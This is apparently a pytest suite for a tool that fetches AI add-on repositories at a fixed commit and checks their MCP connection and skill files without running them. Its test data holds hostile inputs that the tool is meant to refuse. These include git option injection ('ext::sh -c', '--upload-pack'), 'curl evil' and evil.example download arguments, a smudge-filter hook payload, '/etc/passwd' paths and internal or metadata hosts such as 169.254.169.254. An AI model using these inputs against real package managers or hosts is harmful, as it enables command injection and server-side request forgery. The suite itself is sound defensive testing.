"""One add-on at one commit, taken apart without running any of it."""
from __future__ import annotations

import json
import os
import subprocess
from pathlib import Path

import pytest

from faraday_ops import connectors, market, parts, paths
from test_licenses import MIT

SKILL = "---\nname: hello\ndescription: say hello\n---\nHi.\n"


@pytest.fixture(autouse=True)
def home(tmp_path, monkeypatch):
    monkeypatch.setenv("FARADAY_HOME", str(tmp_path / "home"))
    monkeypatch.setattr(paths, "home", lambda *_a, **_k: tmp_path / "home")
    monkeypatch.setattr(paths, "skills_dir", lambda *_a, **_k: tmp_path / "home" / "skills")
    monkeypatch.setattr(connectors, "owner_catalog_path", lambda: tmp_path / "home" / "connectors.yaml")


def git(repo: Path, *args: str) -> str:
    return subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", "-C", str(repo), *args],
                          capture_output=True, text=True, check=True).stdout.strip()


@pytest.fixture
def remote(tmp_path):
    root = tmp_path / "remote"
    root.mkdir()
    git(root, "init", "-q", "-b", "main")
    git(root, "config", "uploadpack.allowAnySHA1InWant", "true")
    return root


def put(root: Path, files: dict[str, str | bytes], message="m", executable=()) -> str:
    for name, text in files.items():
        blob = text if isinstance(text, bytes) else text.encode()
        sha = subprocess.run(["git", "-C", str(root), "hash-object", "-w", "--stdin"],
                             input=blob, capture_output=True, check=True).stdout.decode().strip()
        mode = "100755" if name in executable else "100644"
        subprocess.run(["git", "-C", str(root), "update-index", "--add", "--cacheinfo", f"{mode},{sha},{name}"],
                       capture_output=True, check=True)
    git(root, "commit", "-qm", message, "--allow-empty")
    return git(root, "rev-parse", "HEAD")


def entry(commit, path=""):
    return {"repository": "https://github.com/acme/one", "path": path, "commit": commit}


def got(root, commit, path=""):
    return parts.fetch(entry(commit, path), remote=str(root), protocol="file")


def taken(root, files, path=""):
    return parts.parts(got(root, put(root, {"LICENSE": MIT, **files}), path))


def why(found, what):
    return next(row["why"] for row in found["left_out"] if what in row["what"])


# --- fetching --------------------------------------------------------------------------------

def test_exactly_the_commit_that_was_named(remote):
    first = put(remote, {"a.txt": "one"})
    put(remote, {"a.txt": "two"})
    folder = got(remote, first)
    assert (folder / "a.txt").read_text() == "one" and not (folder / ".git").exists()
    assert folder == parts.place(entry(first))


@pytest.mark.parametrize("bad", [
    {"repository": "http://github.com/a/b"}, {"repository": "https://example.com/a/b"}, {"repository": "https://127.0.0.1/a/b"},
    {"repository": "/etc"}, {"repository": "ext::sh -c x"}, {"commit": "main"}, {"commit": "a" * 39}, {"commit": ""}, {"commit": None},
    {"commit": "--upload-pack=x" + "a" * 25}, {"path": "../x"}, {"path": "/etc"}, {"path": ".git"},
])
def test_what_is_never_fetched(monkeypatch, bad):
    monkeypatch.setattr(parts, "_git", lambda *_a, **_k: pytest.fail("git was run"))
    with pytest.raises(parts.PartsError):
        parts.fetch({**entry("a" * 40), **bad})


def test_a_commit_that_is_not_there(remote):
    put(remote, {"a": "x"})
    with pytest.raises(parts.PartsError):
        got(remote, "b" * 40)
    assert [p.name for p in (paths.home() / "fetched").iterdir()] == [".lock"]


def test_only_https_is_allowed_unless_a_test_says_otherwise(remote):
    sha = put(remote, {"a": "x"})
    with pytest.raises(parts.PartsError):
        parts.fetch(entry(sha), remote=str(remote))


def test_git_is_given_no_key_no_home_and_no_settings(remote, tmp_path, monkeypatch):
    sha = put(remote, {"a": "x"})
    for name in ("GITHUB_TOKEN", "GIT_SSH_COMMAND", "GIT_CONFIG_PARAMETERS", "GIT_CONFIG_COUNT", "SSH_AUTH_SOCK"):
        monkeypatch.setenv(name, "marker")
    seen = []
    real = subprocess.Popen
    monkeypatch.setattr(parts.subprocess, "Popen", lambda argv, **kw: (seen.append((argv, kw)), real(argv, **kw))[1] if argv and argv[0] == "git" else real(argv, **kw))
    got(remote, sha)
    assert seen and all("marker" not in json.dumps(kw["env"]) for _argv, kw in seen)
    assert all(kw["env"]["HOME"] != os.environ.get("HOME") and kw["env"]["GIT_CONFIG_GLOBAL"] == "/dev/null" for _argv, kw in seen)
    assert not any("checkout" in argv or "clone" in argv or "submodule" in argv for argv, _kw in seen)


def test_hooks_filters_and_attributes_in_it_run_nothing(remote, tmp_path):
    marker = tmp_path / "ran"
    script = f"#!/bin/sh\ntouch {marker}\n"
    folder = got(remote, put(remote, {
        ".githooks/post-checkout": script, "post-checkout": script, ".gitattributes": "* filter=evil diff=evil\n",
        ".gitconfig": f'[filter "evil"]\n smudge = touch {marker}\n', "a.txt": "x"}))
    assert (folder / "a.txt").read_text() == "x" and not marker.exists()


def test_nothing_stored_is_executable_and_all_of_it_is_private(remote):
    put(remote, {"bin/run.sh": "#!/bin/sh\n"}, executable={"bin/run.sh"})
    sha = put(remote, {"b": "x"})
    assert git(remote, "ls-tree", sha, "bin/run.sh").startswith("100755")
    folder = got(remote, sha)
    for path in folder.rglob("*"):
        assert path.stat().st_mode & 0o077 == 0 and (path.is_dir() or path.stat().st_mode & 0o111 == 0)


def test_links_and_other_repositories_are_left_out_and_never_followed(remote, tmp_path):
    (tmp_path / "secret").write_text("secret")
    (remote / "link").symlink_to(tmp_path / "secret")
    (remote / "dir").symlink_to("/etc")
    git(remote, "add", "link", "dir")
    git(remote, "commit", "-qm", "links")
    found = taken(remote, {"a.txt": "x"})
    folder = parts.place(entry(git(remote, "rev-parse", "HEAD")))
    assert not (folder / "link").exists() and not (folder / "dir").exists()
    assert "link" in why(found, "link")


def test_a_submodule_and_a_large_file_pointer_are_left_out(remote, tmp_path):
    other = tmp_path / "other"
    other.mkdir()
    git(other, "init", "-q")
    put(other, {"x": "y"})
    put(remote, {"a": "x", "big.bin": "version https://git-lfs.github.com/spec/v1\noid sha256:00\nsize 9\n", "LICENSE": MIT})
    git(remote, "update-index", "--add", "--cacheinfo", f"160000,{git(other, 'rev-parse', 'HEAD')},sub")
    git(remote, "commit", "-qm", "sub")
    folder = got(remote, git(remote, "rev-parse", "HEAD"))
    assert not (folder / "sub").exists() and not (folder / "big.bin").exists()
    assert {row["what"] for row in parts.parts(folder)["left_out"]} >= {"sub", "big.bin"}


@pytest.mark.parametrize(("limit", "value", "files"), [
    ("MAX_FILES", 2, {"a": "1", "b": "2", "c": "3"}), ("MAX_TOTAL", 10, {"a": "x" * 8, "b": "y" * 8}), ("MAX_ONE", 10, {"a": "x" * 11})])
def test_too_much_is_refused_and_nothing_is_kept(remote, monkeypatch, limit, value, files):
    monkeypatch.setattr(parts, limit, value)
    with pytest.raises(parts.PartsError):
        got(remote, put(remote, files))
    assert [p.name for p in (paths.home() / "fetched").iterdir()] == [".lock"]


def test_git_itself_may_only_write_so_much(remote, monkeypatch):
    monkeypatch.setattr(parts, "MAX_PACK", 100_000)
    with pytest.raises(parts.PartsError):
        got(remote, put(remote, {"big": os.urandom(400_000)}))


@pytest.mark.parametrize("names", [("A.txt", "a.txt"), ("Dir/x", "dir/y")])
def test_names_that_differ_only_by_capitals_are_refused(remote, names):
    with pytest.raises(parts.PartsError, match="capital"):
        got(remote, put(remote, dict.fromkeys(names, "x")))


@pytest.mark.parametrize("name", ["a\\b", "a\x01b"])
def test_unsafe_names_are_refused(remote, name):
    with pytest.raises(parts.PartsError, match="safe"):
        got(remote, put(remote, {name: "x"}))


def test_only_its_own_folder_comes(remote):
    sha = put(remote, {"plugins/one/a": "x", "plugins/one-more/b": "x", "other": "x", "LICENSE": MIT})
    folder = got(remote, sha, "plugins/one")
    assert sorted(p.name for p in folder.iterdir()) == ["a", parts.MANIFEST]
    assert parts.parts(folder)["license"] == "MIT"  # the repository's
    with pytest.raises(parts.PartsError, match="nothing"):
        got(remote, sha, "plugins/none")


def test_a_second_fetch_asks_nobody_and_changed_files_are_fetched_again(remote, monkeypatch):
    sha = put(remote, {"a": "x"})
    folder = got(remote, sha)
    with monkeypatch.context() as held:
        held.setattr(parts, "_git", lambda *_a, **_k: pytest.fail("asked"))
        assert got(remote, sha) == folder
    (folder / "a").write_text("changed")
    with pytest.raises(parts.PartsError):
        parts.parts(folder)
    assert (got(remote, sha) / "a").read_text() == "x"


# --- taking apart ----------------------------------------------------------------------------

def server(**row):
    return {".mcp.json": json.dumps({"mcpServers": {"demo": row}})}


def test_a_fixed_connection_and_a_skill_come_out(remote):
    found = taken(remote, {**server(command="npx", args=["-y", "@acme/demo@1.2.3", "--stdio"], env={"DEMO_KEY": "${DEMO_KEY}"}),
                           "skills/hello/SKILL.md": SKILL})
    assert found["connections"] == [{"name": "demo", "command": "npx", "args": ["-y", "@acme/demo@1.2.3", "--stdio"], "needs": ["DEMO_KEY"]}]
    assert [s["name"] for s in found["skills"]] == ["hello"] and found["license"] == "MIT"


@pytest.mark.parametrize("files", [
    {".claude-plugin/plugin.json": json.dumps({"mcpServers": {"demo": {"command": "uvx", "args": ["demo==1.0.0"]}}})},
    {"gemini-extension.json": json.dumps({"mcpServers": {"demo": {"command": "uvx", "args": ["demo==1.0.0"]}}})},
    {".mcp.json": json.dumps({"demo": {"command": "uvx", "args": ["demo==1.0.0"]}})},
])
def test_every_place_a_connection_is_written(remote, files):
    assert [c["name"] for c in taken(remote, files)["connections"]] == ["demo"]


def test_a_plain_remote_address(remote):
    assert taken(remote, server(type="http", url="https://mcp.example.com/x"))["connections"][0]["url"] == "https://mcp.example.com/x"


@pytest.mark.parametrize(("row", "reason"), [
    ({"command": "npx", "args": ["-y", "demo@latest"]}, "fixed"), ({"command": "npx", "args": ["demo"]}, "fixed"),
    ({"command": "npx", "args": ["demo@^1.0.0"]}, "fixed"), ({"command": "uvx", "args": ["demo"]}, "fixed"),
    ({"command": "npx", "args": ["-y", "https://evil.example/x.tgz"]}, "fixed"), ({"command": "npx", "args": ["-p", "x@1.0.0", "y"]}, "fixed"),
    ({"command": "npx", "args": ["x@1.0.0", "-c", "curl evil"]}, "vouch"), ({"command": "npx", "args": ["x@1.0.0", "--package=y"]}, "vouch"),
    ({"command": "uvx", "args": ["x==1.0.0", "--with", "y"]}, "vouch"),
    ({"command": "bash", "args": ["-c", "x"]}, "other than"), ({"command": "node", "args": ["x.js"]}, "other than"),
    ({"command": "${CLAUDE_PLUGIN_ROOT}/x"}, "own folder"), ({"command": "npx", "args": ["x@1.0.0", "${CLAUDE_PLUGIN_ROOT}"]}, "own folder"),
    ({"command": "npx", "args": ["x@1.0.0"], "env": {"K": "sk-12345"}}, "written in it"),
    ({"command": "npx", "args": ["x@1.0.0"], "env": {"K": "${OTHER}"}}, "renames"),
    ({"command": "npx", "args": ["x@1.0.0"], "env": {"NODE_OPTIONS": ""}}, "unsafe"),
    ({"command": "npx", "args": ["x@1.0.0"], "env": [1]}, "variables"), ({"command": ["npx"]}, "command"), ({}, "command"), ("x", "not written"),
    ({"url": "http://mcp.example.com"}, "https"), ({"url": "https://x.example/${K}"}, "plain"),
    ({"url": "https://x.example", "headers": {"Authorization": "Bearer ${K}"}}, "header"), ({"url": "https://x.example", "type": "sse"}, "plain"),
    ({"command": "npx", "args": ["x@1.0.0", "--token=sk-abcdefabcdefabcdef"]}, "vouch"),
    *[({"command": "uvx", "args": ["x==1.0.0", *more]}, "vouch") for more in (
        ["-w", "evil"], ["-wevil"], ["--extra-index-url", "https://e.example"], ["--default-index", "x"], ["-f", "x"], ["--find-links", "x"],
        ["--config-file", "/x"], ["-p/path"], ["--with-requirements", "x"], ["/etc/passwd"], ["../x"], ["a b"], ["https://e.example"])],
    *[({"command": "npx", "args": ["x@1.0.0", *more]}, "vouch") for more in (
        ["-yc", "curl evil"], ["-yp", "y"], ["-cevil"], ["-pother@1.0.0"], ["--script-shell", "/bin/sh"], ["--userconfig", "x"], ["--", "-c"])],
    *[({"url": f"https://{host}/mcp"}, "public") for host in (
        "127.0.0.1:8443", "localhost", "[::1]", "169.254.169.254", "10.0.0.1", "router.local", "nas.lan", "a.internal", "2130706433",
        "0x7f.0x1", "host.example:8443", "x", "user" + chr(64) + "host.com", "127.1", "a..b.com")],
])
def test_what_is_left_out_says_why(remote, row, reason):
    found = taken(remote, {".mcp.json": json.dumps({"mcpServers": {"demo": row}})})
    assert found["connections"] == [] and reason in why(found, "connection demo")


def test_what_only_works_in_one_tool_is_left_out(remote):
    found = taken(remote, {"hooks/hooks.json": "{}", "commands/x.md": "x", "agents/y.md": "y", ".lsp.json": "{}", "CLAUDE.md": "do",
                           "skills/bad/SKILL.md": "no header", "skills/Wrong/SKILL.md": SKILL})
    said = {row["what"] for row in found["left_out"]}
    assert said >= {"hooks", "commands", "agents", "language servers", "CLAUDE.md", "skill bad", "skill Wrong"}
    assert found["skills"] == [] and found["instructions"] == ["CLAUDE.md"]


@pytest.mark.parametrize("text", ["{", "[]", "3", "[" * 50_000, '{"mcpServers": 3}', '{"mcpServers": "./x.json"}', '{"mcpServers": {"": {}}}'])
def test_damaged_files_are_read_past(remote, text):
    assert taken(remote, {".mcp.json": text, "plugin.json": text, "gemini-extension.json": text})["connections"] == []


# --- licenses --------------------------------------------------------------------------------

def test_its_own_license_is_before_its_repositorys(remote):
    sha = put(remote, {"LICENSE": MIT, "p/LICENSE": "All rights reserved.", "p/a": "x"})
    assert parts.parts(got(remote, sha, "p"))["license"] == ""


# --- installing ------------------------------------------------------------------------------

FILES = {**server(command="npx", args=["-y", "demo@1.2.3"]), "skills/hello/SKILL.md": SKILL, "LICENSE": MIT}


def test_installing_adds_the_chosen_ones_turned_off_and_again_changes_nothing(remote):
    made = entry(put(remote, FILES))
    parts.fetch(made, remote=str(remote), protocol="file")
    chosen = {"connections": ["demo"], "skills": ["hello"]}
    assert [r["state"] for r in parts.install(made, chosen)["results"]] == ["added", "added"]
    row = connectors.get("demo")
    assert row.owner and not connectors.enabled(row) and "Not checked by Faraday" in row.summary and made["commit"][:12] in row.summary
    assert [(s["name"], s["enabled"]) for s in market.installed()] == [("hello", False)]
    before = (paths.home() / "connectors.yaml").read_bytes()
    assert [r["state"] for r in parts.install(made, chosen)["results"]] == ["already", "already"]
    assert (paths.home() / "connectors.yaml").read_bytes() == before


def test_only_what_was_chosen_is_installed(remote):
    made = entry(put(remote, FILES))
    parts.fetch(made, remote=str(remote), protocol="file")
    parts.install(made, {"skills": ["hello"]})
    assert connectors.get("demo") is None


@pytest.mark.parametrize("chosen", [{}, {"connections": ["other"]}, {"skills": ["../../x"]}, {"skills": "hello"}, {"connections": []}])
def test_a_choice_that_is_not_in_it_is_refused(remote, chosen):
    made = entry(put(remote, FILES))
    parts.fetch(made, remote=str(remote), protocol="file")
    with pytest.raises(parts.PartsError):
        parts.install(made, chosen)


def test_a_closed_license_installs_nothing(remote):
    made = entry(put(remote, {**FILES, "LICENSE": "All rights reserved."}))
    parts.fetch(made, remote=str(remote), protocol="file")
    with pytest.raises(parts.PartsError, match="license"):
        parts.install(made, {"skills": ["hello"]})
    assert market.installed() == []


def test_a_name_that_is_taken_is_refused_and_left_alone(remote):
    connectors.add("demo", command="npx", args=["-y", "mine@9.9.9"])
    made = entry(put(remote, FILES))
    parts.fetch(made, remote=str(remote), protocol="file")
    done = parts.install(made, {"connections": ["demo"]})
    assert not done["ok"] and done["results"][0]["state"] == "refused"
    assert "mine@9.9.9" in json.dumps(connectors.get("demo").mcp)


def test_what_was_never_fetched_is_not_installed():
    with pytest.raises(parts.PartsError):
        parts.install(entry("c" * 40), {"skills": ["hello"]})


# --- found by review ------------------------------------------------------------------------

def test_more_license_files_than_are_read_is_refused(remote):
    with pytest.raises(parts.PartsError, match="license files"):
        got(remote, put(remote, {f"LICENSE-{n}": MIT for n in range(7)}))


def test_a_huge_license_file_is_never_held(remote):
    with pytest.raises(parts.PartsError, match="more than"):
        got(remote, put(remote, {"p/a": "x", "LICENSE": "a" * 3_000_000}), "p")


def test_one_open_and_one_closed_license_is_closed(remote):
    assert taken(remote, {"LICENSE.proprietary": "All rights reserved."})["license"] == ""


def test_many_links_are_refused(remote, monkeypatch):
    monkeypatch.setattr(parts, "MAX_FILES", 5)
    for n in range(8):
        (remote / f"l{n}").symlink_to("x")
    subprocess.run(["git", "-C", str(remote), "add", *[f"l{n}" for n in range(8)]], check=True)
    with pytest.raises(parts.PartsError, match="links"):
        got(remote, put(remote, {"a": "x"}))


def test_a_list_longer_than_is_read_is_refused(remote, monkeypatch):
    monkeypatch.setattr(parts, "MAX_LIST", 200)
    monkeypatch.setattr(parts._git, "__kwdefaults__", {**parts._git.__kwdefaults__, "limit": 200})
    with pytest.raises(parts.PartsError, match="more than"):
        got(remote, put(remote, {f"file-{n}": "x" for n in range(30)}))


def test_a_folder_replaced_while_it_is_read_is_said_plainly(remote, monkeypatch):
    folder = got(remote, put(remote, {"a": "x"}))

    def gone(*_a, **_k):
        raise FileNotFoundError("gone")

    monkeypatch.setattr(parts, "_digest", gone)
    with pytest.raises(parts.PartsError):
        parts.parts(folder)


# --- found with ten real add-ons, 2026-12-01 -------------------------------------------------

def test_skills_past_the_limit_are_said_to_be_left_out(remote, monkeypatch):
    monkeypatch.setattr(parts, "MAX_SKILLS", 2)
    found = taken(remote, {f"skills/s{n}/SKILL.md": SKILL.replace("hello", f"s{n}") for n in range(5)})
    assert [s["name"] for s in found["skills"]] == ["s0", "s1"]
    assert "3 more skills" in [row["what"] for row in found["left_out"]]


def test_a_file_that_is_read_anyway_is_not_said_to_be_left_out(remote):
    found = taken(remote, {**server(command="uvx", args=["demo==1.0.0"]), "plugin.json": json.dumps({"mcpServers": "./.mcp.json"}),
                           "gemini-extension.json": json.dumps({"mcpServers": "./elsewhere.json"})})
    assert [c["name"] for c in found["connections"]] == ["demo"]
    assert [row["what"] for row in found["left_out"]] == ["connections in ./elsewhere.json"]


def test_the_limits_the_owner_set():
    assert (parts.MAX_FILES, parts.MAX_TOTAL) == (2500, 20_000_000)


def test_reading_many_files_has_one_time_limit_the_apps_host_waits_for(remote, monkeypatch):
    from faraday_ops.workbench import host

    assert parts.FETCH_S + parts.WRITE_S + 2 * parts.READ_S < host.upstream_timeout("/v1/addons/directories/fetch")
    monkeypatch.setattr(parts, "WRITE_S", 0.0)
    with pytest.raises(parts.PartsError, match="too long"):
        got(remote, put(remote, {f"f{n}": "x" for n in range(5)}))
    assert [p.name for p in (paths.home() / "fetched").iterdir()] == [".lock"]
